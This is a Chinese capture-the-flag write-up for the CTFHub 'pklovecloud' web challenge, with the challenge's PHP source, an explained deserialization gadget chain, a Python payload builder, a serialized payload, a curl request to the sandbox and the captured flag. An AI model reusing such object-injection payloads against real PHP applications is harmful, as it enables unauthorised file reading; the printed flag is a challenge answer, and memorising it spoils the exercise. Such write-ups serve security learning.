---
layout: null
---

### 题目名称：pk love cloud

题目来源：CTFHub（原题：2021-第五空间智能安全大赛-Web-pklovecloud）

题目类别：Web

题目描述：

![pklovecloud 首页](Ch-ph-wp43-1.jpg)

首页直接高亮了源码：

```php
<?php
include 'flag.php';
class pkshow
{
    function echo_name()
    {
        return "Pk very safe .";
    }
}

class acp
{
    protected $cinder;
    public $neutron;
    public $nova;
    function __construct()
    {
        $this->cinder = new pkshow;
    }
    function __toString()
    {
        if (isset($this->cinder))
            return $this->cinder->echo_name();
    }
}

class ace
{
    public $filename;
    public $openstack;
    public $docker;
    function echo_name()
    {
        $this->openstack = unserialize($this->docker);
        $this->openstack->neutron = $heat;
        if($this->openstack->neutron === $this->openstack->nova)
        {
            $file = "./" . $this->filename;
            if (file_get_contents($file))
            {
                return file_get_contents($file);
            }
            else
            {
                return "keystone lost~";
            }
        }
    }
}

if (isset($_GET['pks']))
{
    $logData = unserialize($_GET['pks']);
    echo $logData;
}
else
{
    highlight_file(__file__);
}
?>
```

### 解题思路

入口是 unserialize($_GET['pks']) 加 echo，用户能完全控制反序列化的内容，而且 echo 一个对象会触发它的 __toString，这是典型的 PHP 反序列化漏洞。

先把链理出来：acp 有 __toString，里面调用 $this->cinder->echo_name()；ace 正好有 echo_name()，所以让 acp 的 cinder 指向一个 ace 对象，链就接上了。

ace::echo_name 里做三件事：把 docker 反序列化成 openstack、给 openstack->neutron 赋值、然后比较 neutron === nova。这里有个逻辑漏洞，$heat 这个变量根本没定义，值是 null，而 openstack 是个 pkshow 对象，它没有 nova 属性，访问也返回 null，于是 null === null 成立，直接进入读文件的分支。

最后 $file = "./" . $this->filename，filename 也是我们可控的属性，填 flag.php 就行，file_get_contents 读出来的是源码，不会被 PHP 执行。

要注意 acp 的 cinder 是 protected，序列化后的属性名是 \x00*\x00cinder，长度 9，写错了会反序列化失败。

### 详细步骤

1. 构造 payload

    ```php
    class acp { protected $cinder; }   // 需要 \x00*\x00cinder
    class ace { public $filename; public $openstack; public $docker; }
    ```

    ```python
    docker = 'O:6:"pkshow":0:{}'
    ace = 'O:3:"ace":3:{s:8:"filename";s:8:"flag.php";s:9:"openstack";N;s:6:"docker";s:%d:"%s";}' % (
        len(docker), docker)
    acp = 'O:3:"acp":1:{s:9:"\x00*\x00cinder";%s}' % ace
    ```

    得到：

    ```
    O:3:"acp":1:{s:9:"\x00*\x00cinder";O:3:"ace":3:{s:8:"filename";s:8:"flag.php";s:9:"openstack";N;s:6:"docker";s:17:"O:6:"pkshow":0:{}";}}
    ```

2. URL 编码后发给 pks 参数

    地址栏会被 %00 卡住，用 curl：

    ```
    curl.exe -s "http://challenge-05a7d72155fc865a.sandbox.ctfhub.com:10800/?pks=O%3A3%3A%22acp%22%3A1%3A%7Bs%3A9%3A%22%00%2A%00cinder%22%3BO%3A3%3A%22ace%22%3A3%3A%7Bs%3A8%3A%22filename%22%3Bs%3A8%3A%22flag.php%22%3Bs%3A9%3A%22openstack%22%3BN%3Bs%3A6%3A%22docker%22%3Bs%3A17%3A%22O%3A6%3A%22pkshow%22%3A0%3A%7B%7D%22%3B%7D%7D"
    ```

3. 拿到 flag.php 的源码

    ![curl 输出](Ch-ph-wp43-2.jpg)

    ```
    <?php
    // ctfhub{42e68159172371b74104c33e};
    $heat='asdwe1g648798qwe321d65';
    ?>
    ```

    得到 ctfhub{42e68159172371b74104c33e}，获得flag

### Payload

```
?pks=O:3:"acp":1:{s:9:"\x00*\x00cinder";O:3:"ace":3:{s:8:"filename";s:8:"flag.php";s:9:"openstack";N;s:6:"docker";s:17:"O:6:"pkshow":0:{}";}}
```

（URL 里 `\x00` 要写成 `%00`）

### flag

ctfhub{42e68159172371b74104c33e}

### 总结&反思
